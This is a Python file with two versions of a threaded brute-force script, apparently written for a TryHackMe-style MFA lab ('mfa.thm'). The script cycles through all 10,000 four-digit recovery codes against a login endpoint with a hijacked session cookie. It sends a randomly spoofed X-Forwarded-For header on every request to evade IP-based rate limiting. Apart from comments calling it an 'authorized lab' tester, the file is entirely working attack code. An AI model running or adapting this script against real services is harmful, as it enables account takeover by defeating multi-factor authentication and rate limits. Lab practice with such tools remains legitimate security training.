
'''

import random
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests


class CodeTester:

    def __init__(self, url, session_id, headers, workers=10):

        self.url = url
        self.session_id = session_id
        self.headers = headers
        self.workers = workers

        # Signals all workers to stop
        self.stop_event = threading.Event()

        # Stores the valid code
        self.valid_code = None

        # Prevents multiple threads from claiming success
        self.lock = threading.Lock()

    def generate_codes(self):

        for number in range(10000):

            if self.stop_event.is_set():
                break

            yield f"{number:04d}"

    def test_code(self, code):

        # Do not send another request after success
        if self.stop_event.is_set():
            return None

        headers = self.headers.copy()

        # Use only in an authorized lab where this behavior is explicitly permitted
        headers["X-Forwarded-For"] = (
            f"{random.randint(1, 255)}."
            f"{random.randint(0, 255)}."
            f"{random.randint(0, 255)}."
            f"{random.randint(1, 254)}"
        )

        data = {
            "recovery_code": code,
            "s": "106"
        }

        try:

            response = requests.post(
                self.url,
                headers=headers,
                data=data,
                timeout=5
            )

            # Replace this with the actual success indicator
            is_valid = (
                "Invalid or expired recovery code!"
                not in response.text
            )

            if is_valid:

                with self.lock:

                    # Ensure only the first successful thread wins
                    if not self.stop_event.is_set():

                        self.valid_code = code

                        print("\n" + "=" * 50)
                        print(f"[+] VALID CODE FOUND: {code}")
                        print("=" * 50)

                        # Signal every other worker to stop
                        self.stop_event.set()

                        return code

        except requests.RequestException as error:

            print(f"[!] Request error for {code}: {error}")

        return None

    def run(self):

        print("[*] Testing codes...")

        with ThreadPoolExecutor(
            max_workers=self.workers
        ) as executor:

            futures = []

            # Submit codes
            for code in self.generate_codes():

                if self.stop_event.is_set():
                    break

                future = executor.submit(
                    self.test_code,
                    code
                )

                futures.append(future)

            # Watch completed requests
            for future in as_completed(futures):

                result = future.result()

                if result:

                    print(f"\n[+] Code found: {result}")
                    print("[*] Stopping remaining work...")

                    # Cancel futures that have not started
                    for pending in futures:
                        pending.cancel()

                    return result

        print("\n[-] No valid code found.")

        return None


def main():

    print("=== Authorized Code Tester ===")

    url = input(
        "Enter the authorized lab URL: "
    ).strip()

    session_id = input(
        "Enter the session ID: "
    ).strip()

    headers = {
        "Host": input("Host: ").strip(),

        "User-Agent": input("User-Agent: ").strip(),

        "Accept": input("Accept: ").strip(),

        "Accept-Language": "en-US,en;q=0.5",

        "Accept-Encoding": "gzip, deflate, br",

        "Content-Type": input(
            "Content-Type: "
        ).strip(),

        "Origin": input(
            "Origin: "
        ).strip(),

        "Referer": input(
            "Referer: "
        ).strip(),

        "Cookie": f"PHPSESSID={session_id}"
    }

    tester = CodeTester(
        url=url,
        session_id=session_id,
        headers=headers,
        workers=10
    )

    tester.run()


if __name__ == "__main__":
    main()


'''

import random
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests


class CodeTester:

    def __init__(self, url, session_cookie, workers=10):

        self.url = url
        self.workers = workers

        self.stop_event = threading.Event()
        self.valid_code = None
        self.lock = threading.Lock()

        # Default headers
        self.headers = {
            "User-Agent": (
                "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) "
                "Gecko/20100101 Firefox/102.0"
            ),

            "Accept": (
                "text/html,application/xhtml+xml,"
                "application/xml;q=0.9,image/avif,"
                "image/webp,*/*;q=0.8"
            ),

            "Accept-Language": "en-US,en;q=0.5",

            "Accept-Encoding": "gzip, deflate",

            "Content-Type": (
                "application/x-www-form-urlencoded"
            ),

            "Origin": "http://mfa.thm",

            "DNT": "1",

            "Connection": "keep-alive",

            "Referer": url,

            "Upgrade-Insecure-Requests": "1",

            "Priority": "u=0, i"
        }

        # Session cookie
        self.cookies = {
            "PHPSESSID": session_cookie
        }

    def generate_codes(self):

        for number in range(10000):

            if self.stop_event.is_set():
                break

            yield f"{number:04d}"

    def test_code(self, code):

        if self.stop_event.is_set():
            return None

        headers = self.headers.copy()

        # Lab-specific header behavior
        headers["X-Forwarded-For"] = (
            f"{random.randint(1, 255)}."
            f"{random.randint(0, 255)}."
            f"{random.randint(0, 255)}."
            f"{random.randint(1, 254)}"
        )

        data = {
            "recovery_code": code,
            "s": "106"
        }

        try:

            response = requests.post(
                self.url,
                headers=headers,
                cookies=self.cookies,
                data=data,
                timeout=5
            )

            # Change this to the actual success condition
            if "Invalid or expired recovery code!" not in response.text:

                with self.lock:

                    if not self.stop_event.is_set():

                        self.valid_code = code
                        self.stop_event.set()

                        print("\n" + "=" * 50)
                        print(f"[+] VALID CODE FOUND: {code}")
                        print("=" * 50)

                        return code

        except requests.RequestException as error:

            print(f"[!] Request error: {error}")

        return None

    def run(self):

        print("[*] Starting authorized lab test...")

        with ThreadPoolExecutor(
            max_workers=self.workers
        ) as executor:

            futures = []

            for code in self.generate_codes():

                if self.stop_event.is_set():
                    break

                futures.append(
                    executor.submit(
                        self.test_code,
                        code
                    )
                )

            for future in as_completed(futures):

                result = future.result()

                if result:

                    print(f"[+] Code found: {result}")
                    print("[*] Stopping...")

                    for pending in futures:
                        pending.cancel()

                    return result

        print("[-] No valid code found.")

        return None


def main():

    print("=== Authorized OTP Tester ===")

    url = input(
        "Enter the target URL: "
    ).strip()

    session_cookie = input(
        "Enter the session cookie value: "
    ).strip()

    tester = CodeTester(
        url=url,
        session_cookie=session_cookie,
        workers=10
    )

    tester.run()


if __name__ == "__main__":
    main()
